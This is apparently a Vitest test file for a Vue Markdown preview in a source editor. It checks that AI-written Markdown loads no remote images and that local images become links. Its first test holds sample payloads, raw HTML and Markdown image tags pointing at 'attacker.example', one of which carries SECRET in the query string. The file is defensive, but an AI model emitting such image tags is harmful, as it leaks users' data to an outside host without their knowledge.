// Security pass R5-9 (owner decision Q10): the source editor shows a session's Markdown formatted, and an AI writes
// those files. With images on, `![x](https://…)` or a raw `<img src="https://…">` made the person's browser request any
// address the file named. The preview loads no image, as lesson text and teacher notes do; an image of the project's
// own files becomes a link that opens it in the editor's image preview.
import { createSSRApp, h } from "vue";
import { renderToString } from "@vue/server-renderer";
import { describe, expect, it, vi } from "vitest";

// The sanitizer as the browser runs it, where it keeps only the allowlisted tags; a server has no DOM for the real one.
const sanitized = vi.hoisted(() => []);
vi.mock("dompurify", () => ({
  default: () => ({
    isSupported: true,
    addHook() {},
    sanitize(html, config) {
      sanitized.push(config);
      return String(html).replace(/<\/?([a-z][a-z0-9]*)\b[^>]*>/giu,
        (tag, name) => config.ALLOWED_TAGS.includes(name.toLowerCase()) ? tag : "");
    }
  })
}));

const { default: Vibe64SourceMarkdown } = await import("../../src/components/studio/vibe64-session/Vibe64SourceMarkdown.vue");

function render(props) {
  return renderToString(createSSRApp({ render: () => h(Vibe64SourceMarkdown, props) }));
}

describe("source editor Markdown preview images", () => {
  it("loads no image from a remote address, from raw HTML or Markdown", async () => {
    const text = [
      "# Notes",
      "",
      '<img src="https://attacker.example/p?d=SECRET">',
      "",
      'Inline <img src="https://attacker.example/q"> too, and ![a diagram](https://attacker.example/r.png).'
    ].join("\n");
    const html = await render({ path: "docs/notes.md", text });
    expect(html).not.toMatch(/<img/iu);
    expect(html).not.toContain("attacker.example");
    expect(html).toContain("a diagram");
    expect(sanitized.at(-1).ALLOWED_TAGS).not.toContain("img");
  });

  it("shows an image of the project's own files as a link to it", async () => {
    const html = await render({ path: "docs/notes.md", text: "See ![the architecture](images/arch.png)." });
    expect(html).not.toMatch(/<img/iu);
    expect(html).toContain('<a href="images/arch.png">the architecture</a>');
  });

  // Review R4: an image with no alt text became a link with no words, so the person had nothing to see or click.
  it("names an image of the project's own files with no alt text by its path, so its link can be seen and clicked", async () => {
    const html = await render({ path: "docs/notes.md", text: "The screen: ![](images/screen.png)" });
    expect(html).not.toMatch(/<img/iu);
    expect(html).toContain('<a href="images/screen.png">images/screen.png</a>');
  });
});
